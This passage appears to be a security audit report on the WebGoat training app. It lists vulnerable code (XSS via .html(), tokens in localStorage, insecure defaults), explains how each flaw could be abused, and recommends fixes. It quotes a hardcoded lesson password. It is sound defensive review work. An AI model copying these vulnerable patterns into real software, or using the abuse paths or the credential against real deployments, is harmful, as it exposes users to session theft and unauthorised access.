- **Explanation**: Any unhandled exception returns a full Java stack trace to the client. Stack traces disclose internal class names, library versions, file system paths, and occasionally sensitive data (SQL fragments, parameter values), which helps an attacker fingerprint the stack and identify exploitable components.

### [LOW] TLS disabled by default
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319 (Cleartext Transmission of Sensitive Information)
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: HTTPS is disabled unless the operator explicitly enables it, so sessions, passwords, and lesson data are transmitted in cleartext by default. Combined with the advertised `http://` URLs (lines 47, 52, 57), credentials and session cookies are exposed to network eavesdropping.

### [LOW] Placeholder OAuth client secret shipped as default
- **File**: `src/main/resources/application-webgoat.properties:84-85`
- **CWE**: CWE-1188 (Insecure Default Initialization of Resource)
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: If the environment variables are not set, the OAuth client is silently initialized with the dummy secret `dummy` instead of failing to start. The OAuth login flow will then be enabled but broken/misconfigured, and because the registration exists, the (leaked via actuator, see above) placeholder secret and a half-configured login flow become part of the attack surface rather than causing a safe startup failure.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for the `JWT/refresh/login` endpoint is hardcoded in JavaScript that is served to every client. Anyone who loads the page (or views the bundled static resource) can read the credential and authenticate to the endpoint as the user `Jerry` (or any user passed to `login()`), bypassing authentication entirely. Secrets must never be embedded in client-side code; authentication should be performed with user-supplied credentials over a server-validated flow.

### [MEDIUM] Session tokens stored in localStorage, enabling theft via XSS
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Both the access token and the long-lived refresh token are persisted in `localStorage`, which is accessible to any JavaScript running in the page's origin. Any XSS vulnerability (or a compromised third-party script) on this origin can exfiltrate both tokens, allowing the attacker to impersonate the user until the refresh token expires or is revoked — including obtaining new access tokens via the `JWT/refresh/newToken` endpoint. Tokens should be kept in memory or in `HttpOnly`, `Secure`, `SameSite` cookies instead.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM XSS via server-controlled feedback/output rendered with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173` (also `:180`)
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    ...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: The `feedback` and `output` strings returned by the assignment endpoint are inserted into the DOM with jQuery `.html()`, which parses and executes embedded HTML/JavaScript. Many lesson endpoints echo user-supplied input back in `output`/`feedback` (e.g., reflected values, error messages, search results). An attacker who can get any malicious payload into a value that the server reflects into `output` (a query parameter, stored value, username, etc.) achieves arbitrary JavaScript execution in the victim's session (session/cookie theft, CSRF against the WebGoat user). `removeSlashesFromJSON` only strips backslash escapes and provides no HTML encoding. The error path is affected too: `onErrorResponse` (line 156-158) feeds `data.responseText` (attacker-influenced server response body) into `renderFeedback`. The fix is to insert these values as text (`.text()`) or sanitize them before rendering.

### [HIGH] DOM XSS via lesson content and unvalidated parameters rendered as HTML
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47` (also `:216`)
- **CWE**: CWE-79
- **Evidence**:
```js
render: function () {
    this.$el.find('.lesson-content').html(this.model.get('content'));
```
```js
showTestParam: function (param) {
    this.$el.find('.lesson-content').html('test:' + param);
},
```
- **Explanation**: Lesson HTML fetched from the server is injected with `.html()` without sanitization. If any lesson content path allows user-controlled or attacker-influenced markup (user-contributed lesson content, stored lesson data, or a compromised/intercepted response), injected `<script>`/`<img onerror=...>` handlers execute in the user's session. Additionally, `showTestParam` directly concatenates an unescaped `param` into `.html()`, so any caller passing user-controlled data yields immediate DOM XSS. Render with `.text()` or a sanitizer (e.g., DOMPurify) instead.

### [MEDIUM] Dynamic function dispatch from untrusted form attributes enables code execution when content is injectable
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:86-95`
- **CWE**: CWE-79
- **Evidence**:
```js
var prepareDataFunctionName = $(curForm).attr('prepareData');
var callbackFunctionName = $(curForm).attr('callback');
var submitData = (typeof webgoat.customjs[prepareDataFunctionName] === 'function') ? webgoat.customjs[prepareDataFunctionName]() : $(curForm).serialize();
...
var callbackFunction = (typeof webgoat.customjs[callbackFunctionName] === 'function') ? webgoat.customjs[callbackFunctionName] : function () {};
```
- **Explanation**: The callback/prepare/header function names are taken verbatim from `prepareData`, `callback`, `additionalHeaders`, `successCallback`, `failureCallback`, and `informationalCallback` attributes of the lesson's `<form>` elements, and the resolved functions are invoked with attacker-visible data. Because form attributes originate from the same server-supplied lesson HTML that is injected unsanitized (see finding above), any HTML injection into lesson content lets an attacker wire arbitrary existing functions in the `webgoat.customjs` namespace (or reference globals via the prototype chain, since `typeof` checks pass for inherited properties) into these hooks and have them executed with attacker-controlled arguments. This turns a markup-injection bug into full script execution even where inline handlers might be blocked by CSP. Function names should be validated against a strict allowlist.
